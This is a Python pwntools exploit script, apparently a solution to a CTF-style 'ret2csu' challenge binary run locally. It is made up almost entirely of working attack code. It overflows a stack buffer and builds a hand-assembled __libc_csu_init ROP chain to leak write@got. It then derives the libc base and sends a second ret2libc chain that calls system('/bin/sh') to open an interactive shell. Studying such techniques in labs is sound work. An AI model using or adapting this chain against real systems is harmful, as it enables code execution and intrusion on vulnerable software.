#!/usr/bin/env python3
# Traditional ret2csu — everything hand-assembled.
# You locate both __libc_csu_init gadgets yourself, hardcode the register
# layout, set rbx=0 / rbp=1 for the call loop, and pad the 7 post-call pops.
from pwn import *

elf = context.binary = ELF("./ret2csu")
io  = process()

# ── stage 1: hand-built CSU frame to call write(1, write@got, 6) ──────────
CSU_POP  = 0x000000000040120a   # pop rbx;rbp;r12;r13;r14;r15; ret
CSU_CALL = 0x00000000004011f0   # mov rdx,r14; mov rsi,r13; mov edi,r12d; call [r15+rbx*8]

payload  = cyclic(56)
payload += pack(CSU_POP)
payload += pack(0)              # rbx = 0    -> call [r15 + 0]
payload += pack(1)              # rbp = 1    -> loop runs once
payload += pack(1)              # r12 -> edi = 1   (fd)
payload += pack(elf.got.write)  # r13 -> rsi = write@got
payload += pack(6)              # r14 -> rdx = 6   (len)
payload += pack(0x404018)       # r15 -> call target ptr (write@got slot)
payload += pack(CSU_CALL)
payload += pack(0) * 7          # rbx,rbp,r12,r13,r14,r15 + the extra add rsp;pop
payload += pack(elf.sym.vuln)   # return to vuln for stage 2
io.sendline(payload)

io.recv(13)
leak = unpack(io.recv(6), "all")
log.success(f"HEX LEAK  : {hex(leak)}")

libc_base = leak - 0x0000000000108d20   # write offset in this libc (hand-looked-up)
log.success(f"LIBC BASE : {hex(libc_base)}")

# ── stage 2: ret2libc ─────────────────────────────────────────────────────
pop_rdi = 0x0000000000401213
ret     = 0x000000000040101a
bin_sh  = libc_base + 0x1acea4          # hand-looked-up offsets
system  = libc_base + 0x0000000000054bd0

payload = cyclic(56) + pack(pop_rdi) + pack(bin_sh) + pack(ret) + pack(system)
io.sendline(payload)
io.interactive()
